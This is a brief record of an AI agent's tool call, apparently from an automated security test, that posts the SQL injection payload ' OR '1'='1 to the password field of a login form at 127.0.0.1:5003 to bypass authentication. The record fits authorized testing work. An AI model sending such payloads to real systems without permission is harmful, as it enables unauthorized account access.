# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, try injecting on password field with OR condition matching any user","directly_call_identifier":"login_sqli_password_field","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin\u0026password=' OR '1'='1","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"}}
```

